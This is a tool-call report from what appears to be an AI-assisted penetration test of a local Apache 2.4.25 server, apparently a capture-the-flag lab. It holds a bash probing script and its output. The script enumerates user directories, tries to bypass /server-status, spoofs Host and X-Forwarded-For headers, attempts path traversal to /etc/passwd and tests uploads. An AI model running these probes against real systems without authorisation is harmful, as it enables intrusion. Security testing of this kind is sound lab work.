# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-4
- **Identifier**: apache_vhost_userdir_and_icons
- **Call ID**: 3IwxbiMqHTHvTnZXfTSu6DFwjfW

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: |-
    #!/bin/bash
    TARGET="http://127.0.0.1:32829"

    echo "===== 1: /icons/README POST body (what does 200 return?) ====="
    curl -s -X POST "$TARGET/icons/README" --max-time 5 | head -5
    echo ""

    echo "===== 2: Apache mod_userdir paths ====="
    for user in root www-data admin flag ubuntu test; do
      code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/~$user/" --max-time 3)
      echo "/~$user/ -> [$code]"
    done

    echo ""
    echo "===== 3: /server-status variants (403 not 401, try bypass) ====="
    for path in "/server-status?auto" "/server-status?full" "/server-status?server" "/server-status/" "/server-status"; do
      code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET$path" --max-time 3)
      echo "$path -> [$code]"
    done

    echo ""
    echo "===== 4: Host header manipulation ====="
    echo "--- Host: localhost ---"
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "Host: localhost" --max-time 5
    echo "--- Host: 127.0.0.1 ---"
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "Host: 127.0.0.1" --max-time 5
    echo "--- Host: flag.local ---"
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "Host: flag.local" --max-time 5

    echo ""
    echo "===== 5: Path traversal via /icons/ ====="
    echo "--- /icons/../../etc/passwd ---"
    curl -s --path-as-is -o /dev/null -w "[%{http_code}]\n" "$TARGET/icons/../../etc/passwd" --max-time 5
    echo "--- /icons/../../../etc/passwd ---"
    curl -s --path-as-is -o /dev/null -w "[%{http_code}]\n" "$TARGET/icons/../../../etc/passwd" --max-time 5
    echo "--- /icons/..%2f..%2fetc%2fpasswd ---"
    curl -s --path-as-is -o /dev/null -w "[%{http_code}]\n" "$TARGET/icons/..%2f..%2fetc%2fpasswd" --max-time 5
    echo "--- /icons/....//....//etc/passwd ---"
    curl -s --path-as-is -o /dev/null -w "[%{http_code}]\n" "$TARGET/icons/....//....//etc/passwd" --max-time 5

    echo ""
    echo "===== 6: Check /icons/ for all Apache default files ====="
    for f in "README" "blank.gif" "apache_pb22.gif" "apache_pb2b.gif" "apache_pb.gif" "powered.png" "silk" "small" "fancy" "layout"; do
      code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/icons/$f" --max-time 3)
      echo "/icons/$f -> [$code]"
    done

    echo ""
    echo "===== 7: Try CGI/Perl handler paths ====="
    for path in "/perl/" "/python/" "/cgi-bin/" "/fcgi-bin/" "/ssi/" "/include/"; do
      code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET$path" --max-time 3)
      echo "$path -> [$code]"
    done

    echo ""
    echo "===== 8: Check if /icons/ is writable (PUT/POST) ====="
    echo "--- PUT /icons/test.txt ---"
    curl -s -o /dev/null -w "[%{http_code}]\n" -X PUT "$TARGET/icons/test.txt" -d "hello" --max-time 5
    echo "--- POST /icons/ with file upload ---"
    curl -s -o /dev/null -w "[%{http_code}]\n" -X POST "$TARGET/icons/" -F "file=@/etc/hostname" --max-time 5

    echo ""
    echo "===== 9: Response body inspection of 500 (full headers + body) ====="
    curl -s -i "$TARGET/" -H "Authorization: Basic dGVzdDp0ZXN0" --max-time 5 | cat -v | head -20

    echo ""
    echo "===== 10: Try with Connection: Upgrade / different HTTP hints ====="
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "Connection: Upgrade" -H "Upgrade: h2c" --max-time 5
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "X-Forwarded-For: 127.0.0.1" --max-time 5
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "X-Real-IP: 127.0.0.1" --max-time 5
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/" -H "X-Custom-Auth: admin" --max-time 5
    curl -s -o /dev/null -w "[%{http_code}]\n" "$TARGET/?admin=1&role=admin&is_admin=true&auth=true" --max-time 5
shell: ""
timeout: 20
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 20 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1047844067.sh
[info] Stdout(stream):
===== 1: /icons/README POST body (what does 200 return?) =====
Public Domain Icons

     These icons were originally made for Mosaic for X and have been
     included in the NCSA httpd and Apache server distributions in the
     past. They are in the public domain and may be freely included in any

===== 2: Apache mod_userdir paths =====
/~root/ -> [401]
/~www-data/ -> [401]
/~admin/ -> [401]
/~flag/ -> [401]
/~ubuntu/ -> [401]
/~test/ -> [401]

===== 3: /server-status variants (403 not 401, try bypass) =====
/server-status?auto -> [403]
/server-status?full -> [403]
/server-status?server -> [403]
/server-status/ -> [403]
/server-status -> [403]

===== 4: Host header manipulation =====
--- Host: localhost ---

[info] Stdout(stream):
[502]
--- Host: 127.0.0.1 ---

[info] Stdout(stream):
[502]
--- Host: flag.local ---
[502]

===== 5: Path traversal via /icons/ =====
--- /icons/../../etc/passwd ---
[400]
--- /icons/../../../etc/passwd ---
[400]
--- /icons/..%2f..%2fetc%2fpasswd ---
[404]
--- /icons/....//....//etc/passwd ---
[404]

===== 6: Check /icons/ for all Apache default files =====
/icons/README -> [200]
/icons/blank.gif -> [200]
/icons/apache_pb22.gif -> [404]
/icons/apache_pb2b.gif -> [404]
/icons/apache_pb.gif -> [200]
/icons/powered.png -> [404]
/icons/silk -> [404]
/icons/small -> [301]
/icons/fancy -> [404]
/icons/layout -> [404]

===== 7: Try CGI/Perl handler paths =====
/perl/ -> [401]
/python/ -> [401]
/cgi-bin/ -> [401]
/fcgi-bin/ -> [401]
/ssi/ -> [401]
/include/ -> [401]

===== 8: Check if /icons/ is writable (PUT/POST) =====
--- PUT /icons/test.txt ---
[405]
--- POST /icons/ with file upload ---
[404]

===== 9: Response body inspection of 500 (full headers + body) =====
HTTP/1.1 500 Internal Server Error^M
Content-Length: 610^M
Connection: keep-alive^M
Content-Type: text/html; charset=iso-8859-1^M
Date: Fri, 04 Dec 2026 10:11:54 GMT^M
Keep-Alive: timeout=4^M
Proxy-Connection: keep-alive^M
Server: Apache/2.4.25 (Debian)^M
^M
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>500 Internal Server Error</title>
</head><body>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error or
misconfiguration and was unable to complete
your request.</p>
<p>Please contact the server administrator at 
 webmaster@localhost to inform them of the time this error occurred,
 and the actions you performed just before this error.</p>

===== 10: Try with Connection: Upgrade / different HTTP hints =====
[401]
[401]
[401]
[401]
[401]

[info] Execution completed in 7s
``````````

## STDERR

(empty)
